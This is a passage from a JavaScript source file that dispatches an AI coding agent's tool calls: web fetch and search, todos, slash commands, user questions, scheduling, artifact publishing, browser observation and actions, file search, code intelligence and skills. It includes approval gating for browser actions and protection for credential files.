          backgroundSubAgents,
          subAgentUsageSink,
          strictUsageTelemetry,
          onUsageBoundary,
          onUsageSettlement,
          onProviderReceipt,
          onToolCallBoundary,
          onToolCallSettlement,
          backgroundUsageFailureState,
          toolAdmission,
        }),
      );
    }

    case "web_fetch": {
      try {
        const { webFetch } = await import("../lib/web-fetch.js");
        let webFetchConfig = {};
        try {
          const { loadProjectConfig: _lpc, findProjectRoot: _fpr } =
            await import("../lib/project-detector.js");
          const projectRoot = _fpr(cwd);
          if (projectRoot) {
            const cfg = _lpc(projectRoot);
            webFetchConfig = cfg?.webFetch || {};
          }
        } catch (_err) {
          // Config optional — use defaults
        }
        const result = await webFetch(args.url, {
          format: args.format,
          maxBytes: args.maxBytes,
          maxChars: args.maxChars,
          onOverflow: args.onOverflow,
          snapshotId: args.snapshotId,
          query: args.query,
          maxMatches: args.maxMatches,
          contextChars: args.contextChars,
          caseSensitive: args.caseSensitive,
          offset: args.offset,
          timeout: args.timeout,
          config: webFetchConfig,
          hostResourceBudget,
        });
        return attachDescriptor(result);
      } catch (err) {
        return attachDescriptor({ error: `web_fetch failed: ${err.message}` });
      }
    }

    case "web_search": {
      try {
        const { webSearch } = await import("../lib/web-search.js");
        let webSearchConfig = {};
        try {
          const { loadProjectConfig: _lpc, findProjectRoot: _fpr } =
            await import("../lib/project-detector.js");
          const projectRoot = _fpr(cwd);
          if (projectRoot) {
            const cfg = _lpc(projectRoot);
            webSearchConfig = cfg?.webSearch || {};
          }
        } catch (_err) {
          // Config optional — use defaults (auto provider / keyless fallback)
        }
        const result = await webSearch(args.query, {
          provider: args.provider,
          maxResults: args.maxResults,
          maxBytes: args.maxBytes,
          maxSnippetChars: args.maxSnippetChars,
          timeout: args.timeout,
          config: webSearchConfig,
          hostResourceBudget,
        });
        return attachDescriptor(result);
      } catch (err) {
        if (isFormalBudgetError(err)) throw err;
        return attachDescriptor({ error: `web_search failed: ${err.message}` });
      }
    }

    case "todo_write": {
      try {
        const { writeTodos } = await import("../lib/todo-manager.js");
        const result = writeTodos(sessionId, args.todos, {
          ...(Number.isSafeInteger(args.expected_revision)
            ? { expectedRevision: args.expected_revision }
            : {}),
        });
        if (!result.success) {
          return attachDescriptor({
            error: result.error,
            ...(result.code ? { code: result.code } : {}),
            ...(Number.isSafeInteger(result.expectedRevision)
              ? { expectedRevision: result.expectedRevision }
              : {}),
            ...(Number.isSafeInteger(result.actualRevision)
              ? { actualRevision: result.actualRevision }
              : {}),
            ...(result.recoveryStrategy
              ? { recoveryStrategy: result.recoveryStrategy }
              : {}),
          });
        }
        return attachDescriptor({
          success: true,
          count: result.count,
          summary: result.summary,
          revision: result.revision,
        });
      } catch (err) {
        return attachDescriptor({ error: `todo_write failed: ${err.message}` });
      }
    }

    case "slash_command": {
      try {
        const { getCommand, expandCommand, discoverCommands } =
          await import("../lib/slash-commands.js");
        const raw = String(args.command || "").trim();
        if (!raw) {
          return attachDescriptor({
            error: "slash_command requires a non-empty 'command'.",
          });
        }
        // Parse "/name arg1 arg2" exactly like a typed slash command (leading
        // '/' optional). First token is the command name, the rest are args.
        const [head, ...rest] = raw.replace(/^\//, "").split(/\s+/);
        const macro = head ? getCommand(head, cwd) : null;
        if (!macro) {
          const available = discoverCommands(cwd).map((c) => ({
            name: c.name,
            scope: c.scope,
            ...(c.description ? { description: c.description } : {}),
          }));
          return attachDescriptor({
            error: `Unknown slash command "${head}".`,
            availableCommands: available,
            hint:
              available.length === 0
                ? "No user-defined slash commands found in .claude/commands/ or .chainlesschain/commands/."
                : "Call slash_command with one of availableCommands[].name.",
          });
        }
        // allowBang:false — the agent must not get an un-gated shell side
        // channel via a command file. $ARGUMENTS / @file (read) still expand;
        // any !`cmd` is left literal for the model to run via run_shell.
        const { prompt: expanded, warnings } = expandCommand(
          macro,
          rest.filter(Boolean),
          { cwd, allowBang: false },
        );
        return attachDescriptor({
          command: macro.name,
          scope: macro.scope,
          expandedPrompt: expanded,
          ...(warnings?.length ? { warnings } : {}),
          instructions:
            "The expandedPrompt is the command's instructions. Carry them out " +
            "now using your normal tools.",
        });
      } catch (err) {
        return attachDescriptor({
          error: `slash_command failed: ${err.message}`,
        });
      }
    }

    case "ask_user_question": {
      const questionMode = args.mode === "deferred" ? "deferred" : "blocking";
      const questionPurpose = [
        "decision",
        "authorization",
        "preference",
        "information",
      ].includes(args.purpose)
        ? args.purpose
        : "decision";
      if (questionMode === "deferred") {
        if (!["preference", "information"].includes(questionPurpose)) {
          return attachDescriptor({
            error: "deferred_question_requires_non_authoritative_purpose",
            hint: "Authorization and branch-dependent decisions must use mode=blocking. Deferred answers are informational and cannot grant permission.",
          });
        }
        if (
          !interaction ||
          typeof interaction.deferUserQuestion !== "function"
        ) {
          return attachDescriptor({
            error: "deferred_questions_not_supported",
            hint: "This host cannot receive answers out of band. Use mode=blocking or continue autonomously.",
          });
        }
        try {
          const receipt = await interaction.deferUserQuestion({
            question: args.question,
            options: Array.isArray(args.options) ? args.options : null,
            multiSelect: args.multiSelect === true,
            timeoutMs:
              typeof args.timeoutMs === "number" ? args.timeoutMs : 60000,
            defaultValue: args.defaultValue,
            onTimeout: args.onTimeout || "error",
            onReject: args.onReject || "error",
            purpose: questionPurpose,
            sessionId,
            turnId,
            toolUseId: toolCallId,
          });
          return attachDescriptor({
            questionId: receipt.questionId || receipt.id,
            status: "pending",
            mode: "deferred",
            purpose: questionPurpose,
            authorization: false,
            ...(receipt.binding ? { binding: receipt.binding } : {}),
            instructions:
              "Continue only work independent of this answer. A later answer is information, never authorization; use a blocking question for any dependent decision.",
          });
        } catch (err) {
          return attachDescriptor({
            error: `ask_user_question deferred registration failed: ${err.message}`,
          });
        }
      }
      if (!interaction || typeof interaction.askUser !== "function") {
        return attachDescriptor({
          error: "user_not_reachable",
          hint: "Non-interactive context (headless/gateway). Proceed autonomously using best judgement.",
        });
      }
      try {
        const answer = await interaction.askUser({
          question: args.question,
          options: Array.isArray(args.options) ? args.options : null,
          multiSelect: args.multiSelect === true,
          timeoutMs:
            typeof args.timeoutMs === "number" ? args.timeoutMs : 60000,
          defaultValue: args.defaultValue,
          onTimeout: args.onTimeout || "error",
          onReject: args.onReject || "error",
          sessionId,
          turnId,
          toolUseId: toolCallId,
        });
        return attachDescriptor({ answer });
      } catch (err) {
        const failureKind =
          err?.code === "USER_TIMEOUT"
            ? "timeout"
            : [
                  "USER_REJECTED",
                  "INTERACTION_REJECTED",
                  "INTERACTION_CANCELLED",
                ].includes(err?.code)
              ? "reject"
              : null;
        const strategy =
          failureKind === "timeout"
            ? args.onTimeout || "error"
            : failureKind === "reject"
              ? args.onReject || "error"
              : "error";
        if (failureKind && strategy === "useDefault") {
          if (!Object.prototype.hasOwnProperty.call(args, "defaultValue")) {
            return attachDescriptor({
              error: `${failureKind === "timeout" ? "user_timeout" : "user_rejected"}: useDefault requires defaultValue`,
            });
          }
          return attachDescriptor({
            answer: args.defaultValue,
            fallback: "default",
            reason: failureKind,
          });
        }
        if (failureKind && strategy === "skip") {
          return attachDescriptor({
            answer: null,
            skipped: true,
            reason: failureKind,
          });
        }
        if (failureKind === "timeout") {
          return attachDescriptor({
            error: "user_timeout",
            hint: "User did not respond in time. Proceed with best judgement.",
          });
        }
        if (failureKind === "reject") {
          return attachDescriptor({
            error: "user_rejected",
            hint: "The user declined this question. Do not assume consent.",
          });
        }
        return attachDescriptor({
          error: `ask_user_question failed: ${err.message}`,
        });
      }
    }

    case "search_sessions": {
      try {
        const { SessionSearchIndex } = await import("../lib/session-search.js");
        const { bootstrap } = await import("./bootstrap.js");
        const ctx = await bootstrap({ verbose: false });
        if (!ctx.db) {
          return attachDescriptor({
            error: "Database not available for session search",
          });
        }
        const index = new SessionSearchIndex(ctx.db);
        index.ensureTables();
        const results = index.search(args.query, {
          limit: args.limit || 10,
        });
        return attachDescriptor({
          query: args.query,
          results,
          count: results.length,
        });
      } catch (err) {
        return attachDescriptor({
          error: `Session search failed: ${err.message}`,
        });
      }
    }

    case "notify": {
      try {
        const { sendAgentNotification } =
          await import("../lib/agent-notify.js");
        const outcome = await sendAgentNotification({
          title: args.title,
          body: args.body,
          level: args.level,
        });
        return attachDescriptor(outcome);
      } catch (err) {
        return attachDescriptor({ error: `notify failed: ${err.message}` });
      }
    }

    case "schedule": {
      if (
        ["wakeup", "cron", "monitor"].includes(
          String(args.action || "").toLowerCase(),
        )
      ) {
        const refusal = ephemeralWorktreeConsumerRefusal("Deferred schedule");
        if (refusal) return attachDescriptor(refusal);
      }
      try {
        const { AgentScheduleStore } =
          await import("../lib/agent-schedule-store.js");
        const { parseDuration } = await import("../lib/loop.js");
        const store = new AgentScheduleStore();
        const action = String(args.action || "").toLowerCase();
        // Optional lifecycle knobs shared by all create actions: `expires` is a
        // duration after which an un-fired entry retires (never re-fires); `jitter`
        // is a per-entry spread so tasks sharing a cron minute fan out instead of
        // firing as a thundering herd.
        const expiresInMs = args.expires ? parseDuration(args.expires) : null;
        const jitterMs = args.jitter ? parseDuration(args.jitter) : 0;
        // Optional per-task execution policy for wakeup/cron: the scheduled run
        // can carry its OWN permission mode, worktree isolation and turn budget
        // instead of inheriting whatever ambient env `cc agenda run` runs in.
        // The store validates/drops each field; monitors ignore it.
        const runPolicy = {
          permissionMode: args.permission_mode || null,
          worktree: args.worktree === true,
          maxTurns: args.max_turns ?? null,
          goalCondition: args.goal_condition || null,
          maxOuterTurns: args.max_outer_turns ?? null,
          goalMaxTokens: args.goal_max_tokens ?? null,
          goalMaxCost: args.goal_max_cost ?? null,
          goalMaxTime: args.goal_max_time ?? null,
          // P1-8: action classes this unattended task may still perform (e.g.
          // "publish", "external_message"). Accepts an array or a comma list.
          unattendedAllowlist: Array.isArray(args.unattended_allow)
            ? args.unattended_allow
            : typeof args.unattended_allow === "string"
              ? args.unattended_allow
                  .split(",")
                  .map((s) => s.trim())
                  .filter(Boolean)
              : null,
        };
        if (action === "wakeup") {
          if (!args.prompt) {
            return attachDescriptor({
              error: "schedule wakeup requires a prompt",
            });
          }
          const delayMs = args.delay ? parseDuration(args.delay) : 0;
          const entry = store.scheduleWakeup({
            prompt: args.prompt,
            delayMs,
            label: args.label || null,
            expiresInMs,
            jitterMs,
            ...runPolicy,
          });
          return attachDescriptor({
            scheduled: entry,
            hint: "Run `cc agenda run` (e.g. via cron or `cc loop`) to fire due entries.",
          });
        }
        if (action === "cron") {
          if (!args.prompt || !args.cron) {
            return attachDescriptor({
              error: "schedule cron requires a prompt and a cron expression",
            });
          }
          const entry = store.createCron({
            prompt: args.prompt,
            cron: args.cron,
            timeZone: args.timezone || null,
            label: args.label || null,
            expiresInMs,
            jitterMs,
            ...runPolicy,
          });
          return attachDescriptor({ scheduled: entry });
        }
        if (action === "monitor") {
          if (!args.command) {
            return attachDescriptor({
              error: "schedule monitor requires a command",
            });
          }
          const intervalMs = args.interval
            ? parseDuration(args.interval)
            : 60000;
          const entry = store.createMonitor({
            command: args.command,
            // Bind the persisted command to the host/session workspace. This
            // value comes from executeTool's trusted context, never model args.
            workspaceCwd: path.resolve(cwd),
            intervalMs,
            stopWhen: args.stop_when || null,
            notify: args.notify_title ? { title: args.notify_title } : null,
            maxChecks: args.max_checks ?? null,
            label: args.label || null,
            expiresInMs,
            jitterMs,
          });
          return attachDescriptor({ scheduled: entry });
        }
        if (action === "list") {
          return attachDescriptor({ entries: store.list() });
        }
        if (action === "cancel") {
          if (!args.id) {
            return attachDescriptor({
              error: "schedule cancel requires an id",
            });
          }
          const removed = store.cancel(args.id);
          return attachDescriptor({
            cancelled: removed ? removed.id : null,
            found: Boolean(removed),
          });
        }
        return attachDescriptor({
          error: `unknown schedule action "${args.action}". Valid: wakeup, cron, monitor, list, cancel.`,
        });
      } catch (err) {
        return attachDescriptor({ error: `schedule failed: ${err.message}` });
      }
    }

    case "publish_artifact": {
      // P1 #10: copy a finished deliverable into the user's artifact store.
      // Only METADATA returns to the conversation (the transcript never
      // carries the file body); `cc artifacts` lists/inspects/cleans.
      try {
        const { ArtifactStore, publicArtifactMetadata } =
          await import("../lib/artifact-store.js");
        const store = new ArtifactStore();
        const entry = store.publish({
          filePath: path.resolve(cwd, String(args.path || "")),
          title: args.title,
          kind: args.kind,
          ttlDays: args.ttl_days,
          sessionId: sessionId ? String(sessionId) : null,
        });
        return attachDescriptor({
          published: publicArtifactMetadata(entry),
          hint: "The user can browse this with `cc artifacts list` / `cc artifacts show <id>`.",
        });
      } catch (err) {
        return attachDescriptor({
          error: `publish_artifact failed: ${err.message}`,
        });
      }
    }

    case "browser_state": {
      // P1 #8: first-class Chrome CDP observation — the agent side of the
      // "locate error → fix → verify" web loop against the user's real,
      // logged-in browser (`cc browse chrome launch`). DOM is capped harder
      // than the CLI command's 150k default so a page dump cannot flood the
      // conversation; screenshots go to a generated temp file (never an
      // agent-chosen path) to keep the tool strictly read-only.
      try {
        const { captureState } = await import("../lib/chrome-connector.js");
        const screenshotPath = args.screenshot
          ? path.join(os.tmpdir(), `cc-browser-state-${Date.now()}.png`)
          : null;
        const state = await captureState({
          port: args.port != null ? Number(args.port) : undefined,
          tab: args.tab != null ? Number(args.tab) : undefined,
          reload: args.reload === true,
          watchMs: args.watch_ms != null ? Number(args.watch_ms) : undefined,
          includeDom: args.include_dom !== false,
          domCap: args.dom_cap != null ? Number(args.dom_cap) : 40000,
          screenshotPath,
        });
        if (!state.ok) {
          return attachDescriptor({
            error: `browser_state failed: ${state.error}`,
          });
        }
        const safeState = { ...state };
        if (state.screenshotPath) {
          const promoted = await promoteBrowserScreenshot(
            state.screenshotPath,
            {
              sessionId,
              title: `Browser state — ${state.title || "page"}`,
            },
          );
          delete safeState.screenshotPath;
          delete safeState.screenshotRef;
          if (promoted.artifact) {
            safeState.screenshotArtifact = promoted.artifact;
            safeState.screenshotRef = promoted.artifact.id;
          } else {
            safeState.screenshotArtifactError = promoted.error;
          }
        }
        return attachDescriptor(safeState);
      } catch (err) {
        return attachDescriptor({
          error: `browser_state failed: ${err.message}`,
        });
      }
    }

    case "browser_act": {
      // Gap-analysis #6: the ACTION side of the Chrome connector.
      // browser_state stays the read-only default; browser_act explicitly
      // drives the user's logged-in browser (click/type/press/navigate/
      // waitForSelector/screenshot/assertText) and is gated like run_code:
      // HIGH risk through the ApprovalGate (CONFIRM even on the trusted/auto
      // tier), pre-authorizable only by an explicit settings allow rule
      // (ruleAllowed). Unlike run_code there is no legacy ungated behavior to
      // preserve, so the gate applies whenever an ApprovalGate is wired —
      // headless without a confirmer fails closed. Screenshot paths are
      // generated inside performActions (never agent-chosen), and each
      // executed step is audit-logged to ~/.chainlesschain/browser-actions/.
      try {
        if (
          approvalGate &&
          !ruleAllowed &&
          typeof approvalGate.decide === "function"
        ) {
          const { APPROVAL_RISK, APPROVAL_DECISION } =
            await import("@chainlesschain/session-core");
          const summary = Array.isArray(args.actions)
            ? args.actions
                .map((a) => a?.type)
                .filter(Boolean)
                .slice(0, 10)
                .join(",")
            : "";
          const gate = await approvalGate.decide({
            sessionId,
            riskLevel: APPROVAL_RISK.HIGH,
            tool: "browser_act",
            args: { actions: summary },
          });
          if (gate.decision !== APPROVAL_DECISION.ALLOW) {
            const tierLabel =
              typeof gate.policy === "string" ? `"${gate.policy}" ` : "";
            return attachDescriptor({
              error: `[ApprovalGate] browser_act denied by the ${tierLabel}approval policy (via ${gate.via}). Retrying won't help — driving the user's browser needs their approval. Tell the user (they can approve it or relax the policy) and continue with other work.`,
              approval: {
                decision: gate.decision,
                via: gate.via,
                riskLevel: "high",
                policy: gate.policy,
              },
            });
          }
        }
        const { performActions } = await import("../lib/chrome-connector.js");
        const result = await performActions(args.actions, {
          port: args.port != null ? Number(args.port) : undefined,
          cdpUrl: args.cdp_url != null ? String(args.cdp_url) : null,
          tab: args.tab != null ? Number(args.tab) : undefined,
          continueOnError: args.continue_on_error === true,
          sessionId: sessionId ? String(sessionId) : null,
          evidenceBinding: browserEvidenceBinding,
          originGrants: browserOriginGrants,
          expectedGrantRevisions: browserExpectedGrantRevisions,
          replaySourceEnvelope: browserReplaySourceEnvelope,
          replayAllowSideEffects: browserReplayAllowSideEffects,
          replayAllowCredentials: browserReplayAllowCredentials,
          resolveUploadArtifact: (artifactId) =>
            resolveBrowserUploadArtifact(artifactId, sessionId),
        });
        if (!result.ok && result.error) {
          // Nothing ran (validation / attach failure) — surface as an error.
          // A step-level failure returns the per-step outcomes instead so the
          // model can see exactly which step broke.
          return attachDescriptor({
            error: `browser_act failed: ${result.error}`,
          });
        }
        const safeResult = { ...result, steps: [] };
        for (let i = 0; i < (result.steps || []).length; i += 1) {
          const originalStep = result.steps[i];
          const step = { ...originalStep };
          if (originalStep.screenshotPath) {
            const promoted = await promoteBrowserScreenshot(
              originalStep.screenshotPath,
              {
                sessionId,
                title: `Browser action screenshot ${i + 1}`,
              },
            );
            delete step.screenshotPath;
            delete step.screenshotRef;
            if (promoted.artifact) {
              step.screenshotArtifact = promoted.artifact;
              step.screenshotRef = promoted.artifact.id;
              step.detail = `screenshot artifact: ${promoted.artifact.id}`;
            } else {
              step.screenshotArtifactError = promoted.error;
              step.detail = promoted.error;
            }
          }
          if (originalStep.downloadPath) {
            const promoted = await promoteBrowserDownload(
              originalStep.downloadPath,
              {
                sessionId,
                title: `Browser download ${i + 1} — ${originalStep.downloadSuggestedName || "file"}`,
              },
            );
            delete step.downloadPath;
            delete step.downloadRef;
            if (promoted.artifact) {
              step.downloadArtifact = promoted.artifact;
              step.downloadRef = promoted.artifact.id;
              step.detail = `download artifact: ${promoted.artifact.id}`;
            } else {
              step.downloadArtifactError = promoted.error;
              step.detail = promoted.error;
            }
          }
          safeResult.steps.push(step);
        }
        if (result.evidence) {
          const publishedEvidence = await publishBrowserEvidence(
            result.evidence,
            sessionId,
          );
          safeResult.evidence = result.evidence;
          if (publishedEvidence.artifact) {
            safeResult.evidenceArtifact = publishedEvidence.artifact;
            safeResult.evidenceRef = publishedEvidence.artifact.id;
          } else {
            safeResult.evidenceArtifactError = publishedEvidence.error;
            safeResult.evidencePublicationFailed = true;
            safeResult.ok = false;
            safeResult.retrySafe = false;
            safeResult.recovery =
              "Browser actions may have completed, but canonical evidence publication failed; do not retry side effects automatically.";
          }
        }
        return attachDescriptor(safeResult);
      } catch (err) {
        return attachDescriptor({
          error: `browser_act failed: ${err.message}`,
        });
      }
    }

    case "search_files": {
      if (typeof args.path === "string" && args.path.length > 0) {
        const file = path.resolve(cwd, args.path);
        const { credentialFileReason } =
          await import("../lib/credential-guard.js");
        const reason =
          credentialFileReason(file) ||
          (fs.existsSync(file)
            ? credentialFileReason(fs.realpathSync(file))
            : null);
        if (reason)
          return attachDescriptor({
            error:
              "Credential file content is protected; use read_file with confirmation",
            code: "ERR_CREDENTIAL_FILE",
          });
        if (fs.existsSync(file) && fs.statSync(file).isDirectory()) {
          return attachDescriptor({
            error:
              "search_files path must name a file; use directory for a folder search",
            code: "ERR_TEXT_SEARCH_DIRECTORY",
            hint: "For text inside this directory, retry search_files with directory, pattern and content_search:true, omitting path. Without content_search:true, directory searches match filenames only.",
            suggestedArguments: {
              directory: args.path,
              pattern: args.pattern,
              content_search: true,
            },
          });
        }
        const { searchTextFile } = await import("../lib/text-file-search.js");
        const result = await searchTextFile(
          file,
          { ...args, hostResourceBudget },
          readFilePageMaxChars < MAX_TOOL_RESULT_CHARS
            ? {
                // executeTool adds telemetry and the tool descriptor after
                // worker paging. Leave room for their copies of the arguments.
                maxPageBytes: Math.max(
                  1024,
                  readFilePageMaxChars -
                    512 -
                    2 * Buffer.byteLength(JSON.stringify(args)),
                ),
              }
            : undefined,
        );
        observeReadEncoding(file, result);
        return attachDescriptor({
          ...result,
          path: file,
          ...(result.matches
            ? {
                matches: result.matches.map((match) => ({
                  ...match,
                  nextRead: { path: args.path, ...match.nextRead },
                })),
              }
            : {}),
        });
      }
      // An explicit directory scopes the search to one root; otherwise span
      // cwd plus any --add-dir roots so cross-package searches find matches.
      const workspaceRoots = workspaceRootsFor(cwd, additionalDirectories);
      const roots = args.directory
        ? [path.resolve(cwd, args.directory)]
        : workspaceRoots;
      if (args.content_search) {
        const { searchDirectoryContents } =
          await import("../lib/text-file-search.js");
        const maxPageBytes = Math.max(
          0,
          Math.min(
            24000,
            readFilePageMaxChars -
              512 -
              2 * Buffer.byteLength(JSON.stringify(args)),
          ),
        );
        return attachDescriptor(
          await searchDirectoryContents(roots, args, {
            denied: canonicalReadExclusions(cwd, sandbox?.policy),
            hostResourceBudget,
            maxPageBytes,
          }),
        );
      }
      const built = buildSearchCommand({
        pattern: args.pattern,
        isContent: false,
      });
      if (built.error) return attachDescriptor({ error: built.error });
      const { offset = 0, maxMatches = 20 } = args;
      if (
        !Number.isSafeInteger(offset) ||
        offset < 0 ||
        !Number.isSafeInteger(maxMatches) ||
        maxMatches < 1 ||
        maxMatches > 100
      )
        return attachDescriptor({
          code: "ERR_TEXT_SEARCH_OPTIONS",
          error: "Use a nonnegative integer offset and maxMatches 1..100.",
        });
      const cmd = built.cmd;
      const limit = offset + maxMatches + 1;
      const hits = [];
      const seen = new Set();
      const searchFailures = [];
      for (const root of roots) {
        if (hits.length >= limit) break;
        const ictx = {
          limit,
          isContent: false,
          fileKey(name) {
            const file = path.resolve(root, name);
            if (!sandbox?.policy?.denyRead?.length && roots.length === 1)
              return file;
            const check = resolveSandboxPolicyPath(file, {
              cwd,
              workspaceRoots,
              sandbox,
              access: "read",
            });
            return check.ok ? check.canonicalPath : null;
          },
          root,
          multiRoot: roots.length > 1,
          seen,
          hits,
        };
        try {
          if (!fs.existsSync(root)) {
            searchFailures.push({ root, code: "ENOENT" });
            continue;
          }
          const output = runSearchProcess(cmd, {
            cwd: root,
            encoding: "utf8",
            timeout: 10000,
            // Uncapped native search output can exceed execSync's 1 MB default.
            // Allow more headroom and preserve partial hits on ENOBUFS below.
            maxBuffer: 8 * 1024 * 1024,
          });
          _ingestSearchOutput(output, ictx);
        } catch (err) {
          // A maxBuffer overflow still carries the first 8 MB of matches in
          // err.stdout — ingest those rather than dropping every hit as a false
          // "No matches found". Exit 1 with no signal/code means no matches;
          // timeouts and process failures are incomplete searches, not absence.
          if (err && err.stdout) _ingestSearchOutput(err.stdout, ictx);
          if (err?.status !== 1 || err?.signal || err?.code) {
            searchFailures.push({
              root,
              code: err?.code || "ERR_SEARCH_PROCESS",
              exitCode: err?.status ?? null,
            });
          }
        }
      }

      const files = hits.slice(offset, offset + maxMatches);
      const hasMore = hits.length > offset + files.length;
      const page = {
        files,
        hasMore,
        nextOffset: hasMore ? offset + files.length : null,
      };
      if (searchFailures.length) {
        return attachDescriptor({
          ...page,
          error: "Search did not complete; returned hits may be partial",
          code: "ERR_SEARCH_INCOMPLETE",
          failures: searchFailures,
          truncated: true,
          hint: "Do not infer that the requested text or files are absent. Narrow directory to an existing relevant folder, or use path for a known file. Inspect the failure code before retrying the same search.",
        });
      }
      if (files.length === 0) {
        return attachDescriptor({
          ...page,
          message: offset ? "No further matches" : "No matches found",
          hint: "This searched filenames only. To find text inside files, set content_search:true and scope directory, or supply path for a known file.",
        });
      }
      return attachDescriptor(page);
    }

    case "code_intelligence": {
      const action = String(args.action || "").trim();
      const positionActions = new Set([
        "definition",
        "references",
        "hover",
        "rename_preview",
      ]);
      // Validate up front so the model gets a precise correction instead of a
      // cryptic crash deep in the LSP layer.
      if (action !== "workspace_symbols" && !args.file) {
        return attachDescriptor({
          error: `code_intelligence action "${action}" requires "file".`,
        });
      }
      if (
        positionActions.has(action) &&
        (args.line == null || args.col == null)
      ) {
        return attachDescriptor({
          error: `code_intelligence action "${action}" requires 1-based "line" and "col".`,
        });
      }
      if (action === "workspace_symbols" && !args.query) {
        return attachDescriptor({
          error: `code_intelligence action "workspace_symbols" requires "query".`,
        });
      }
      if (action === "rename_preview" && !args.new_name) {
        return attachDescriptor({
          error: `code_intelligence action "rename_preview" requires "new_name".`,
        });
      }
      // Multi-root workspace (P2 LSP): key the shared server pool on the root
      // that actually CONTAINS the file — a file inside an `--add-dir` root
      // gets that project's language server, not the cwd's. Single-root
      // sessions resolve to cwd exactly as before (byte-identical).
      const file = args.file ? path.resolve(cwd, args.file) : null;
      const wsRoots = workspaceRootsFor(cwd, additionalDirectories);
      const ci = await _getSharedCodeIntel(
        file ? pickRootForFile(file, wsRoots) : cwd,
      );
      let res;
      try {
        switch (action) {
          case "definition":
            res = await ci.definition(file, args.line, args.col);
            break;
          case "references":
            res = await ci.references(file, args.line, args.col);
            break;
          case "hover":
            res = await ci.hover(file, args.line, args.col);
            break;
          case "document_symbols":
            res = await ci.documentSymbols(file);
            break;
          case "workspace_symbols": {
            // Fan out across EVERY workspace root and merge — symbols from an
            // --add-dir project are stamped with their `root` so same-named
            // symbols stay unambiguous. One root → the exact legacy call.
            if (wsRoots.length > 1) {
              const perRoot = [];
              for (const r of wsRoots) {
                try {
                  const rci = await _getSharedCodeIntel(r);
                  perRoot.push(await rci.workspaceSymbols(String(args.query)));
                } catch (err) {
                  perRoot.push({
                    available: false,
                    reason: err?.message || "workspace_symbols failed",
                  });
                }
              }
              res = mergeWorkspaceSymbolResults(perRoot, wsRoots);
            } else {
              res = await ci.workspaceSymbols(String(args.query));
            }
            break;
          }
          case "diagnostics":
            res = await ci.diagnostics(file);
            break;
          case "rename_preview":
            res = await ci.renamePreview(
              file,
              args.line,
              args.col,
              args.new_name,
            );
            break;
          default:
            return attachDescriptor({
              error:
                `Unknown code_intelligence action "${action}". Valid: definition, ` +
                `references, hover, document_symbols, workspace_symbols, ` +
                `diagnostics, rename_preview.`,
            });
        }
      } catch (err) {
        return attachDescriptor({
          error: `code_intelligence failed: ${err.message}`,
        });
      }
      // No language server installed for this file — tell the agent to fall back
      // rather than looping on an empty result.
      if (res && res.available === false) {
        return attachDescriptor({
          unavailable: true,
          reason: res.reason,
          hint: "No language server available — use search_files / read_file instead.",
        });
      }
      return attachDescriptor(res);
    }

    case "list_dir": {
      const dirPath = args.path ? path.resolve(cwd, args.path) : cwd;
      if (!fs.existsSync(dirPath)) {
        return attachDescriptor({ error: `Directory not found: ${dirPath}` });
      }
      // Clear error instead of the cryptic "ENOTDIR" readdirSync throws on a file.
      if (!fs.statSync(dirPath).isDirectory()) {
        return attachDescriptor({
          error: `Path is a file, not a directory: ${dirPath}. Use read_file to read it.`,
        });
      }
      const entries = fs.readdirSync(dirPath, { withFileTypes: true });
      return attachDescriptor(
        await _withSubtreeInstructions(
          {
            entries: entries.map((e) => ({
              name: e.name,
              type: e.isDirectory() ? "dir" : "file",
            })),
          },
          dirPath,
          cwd,
          subtreeInstructionScope,
        ),
      );
    }

    case "run_skill": {
      throwIfAborted(signal, "run_skill interrupted before discovery");
      const allSkills = await raceWithAbort(
        filterSkillsByCwd(
          skillLoader.getResolvedSkills().filter(skillAllowed),
          cwd,
        ),
        signal,
        "run_skill interrupted during discovery",
      );
      throwIfAborted(signal, "run_skill interrupted during discovery");
      if (allSkills.length === 0) {
        return attachDescriptor({
          error: _skillAllowlist
            ? "No skills are available to this sub-agent (restricted by its contract's skill allow-list)."
            : "No skills found. Make sure you're in the ChainlessChain project root or have skills installed.",
        });
      }
      let match = allSkills.find(
        (s) => s.id === args.skill_name || s.dirName === args.skill_name,
      );
      let admittedSkillBody = "";
      if (!match || !match.hasHandler) {
        return attachDescriptor({
          error: `Skill "${args.skill_name}" not found or has no handler. Use list_skills to see available skills.`,
        });
      }
      const skillExecutionLease = skillLoader.acquireSkillExecution?.(match, {
        signal,
      });
      const skillExecutionSignal = skillExecutionLease?.signal || signal;
      const selectedSkillName = match.id || match.dirName;
      const runtimeAdmissionContext = {
        llmOptions,
        effectiveAllowedToolNames: [
          "read_file",
          "search_files",
          "list_dir",
        ].filter(
          (tool) =>
            !Array.isArray(effectiveAllowedToolNames) ||
            effectiveAllowedToolNames.includes(tool),
        ),
      };
      const assertRuntime = () =>
        assertSkillRuntimeAdmission({
          skill: match,
          loader: skillLoader,
          admission: skillRuntimeAdmission,
          required: skillRuntimeAdmissionRequired,
          expectedSkillName: selectedSkillName,
          context: runtimeAdmissionContext,
        });
      let runtimeEligibility;
      try {
        skillExecutionLease?.assertActive?.();
        runtimeEligibility = assertRuntime();
        if (typeof skillLoader.materializeSkillForExecution === "function") {
          match = await raceWithAbort(
            skillLoader.materializeSkillForExecution(match, {
              ...runtimeAdmissionContext,
              sessionId,
              turnId,
              loadedBecause: "run_skill",
              bodyIncluded: true,
              signal: skillExecutionSignal,
            }),
            skillExecutionSignal,
            "run_skill interrupted during authorization",
          );
        } else if (typeof skillLoader.materializeSkill === "function") {
          match = skillLoader.materializeSkill(match, {
            ...runtimeAdmissionContext,
            sessionId,
            turnId,
            loadedBecause: "run_skill",
            bodyIncluded: true,
            signal: skillExecutionSignal,
          });
        }
        skillExecutionLease?.assertActive?.();
        runtimeEligibility = assertRuntime();
        throwIfAborted(
          skillExecutionSignal,
          "run_skill interrupted during materialization",
        );
        // A custom loader is not an authority to raise host model-input caps.
        // Re-admit at the final consumer before constructing the child task.
        admittedSkillBody = match?.body;
        admitSkillPrompt(admittedSkillBody, skillLoader.getLimits?.());
      } catch (error) {
        skillExecutionLease?.release?.();
        if (
          signal?.aborted ||
          skillExecutionSignal?.aborted ||
          isAbortError(error)
        ) {
          throw error;
        }
        return attachDescriptor({
          error: `Skill "${args.skill_name}" body could not be loaded: ${error.message}`,
          ...(error?.code ? { code: error.code } : {}),
          policy: {
            decision: "blocked",
            via: "skill-execution-boundary",
          },
        });
      }

      if (match.isolation === true) {
        const refusal = ephemeralWorktreeConsumerRefusal(
          "Isolated skill child",
        );
        if (refusal) {
          skillExecutionLease?.release?.();
          return attachDescriptor(refusal);
        }
      }

      const selectedSkillDigest =
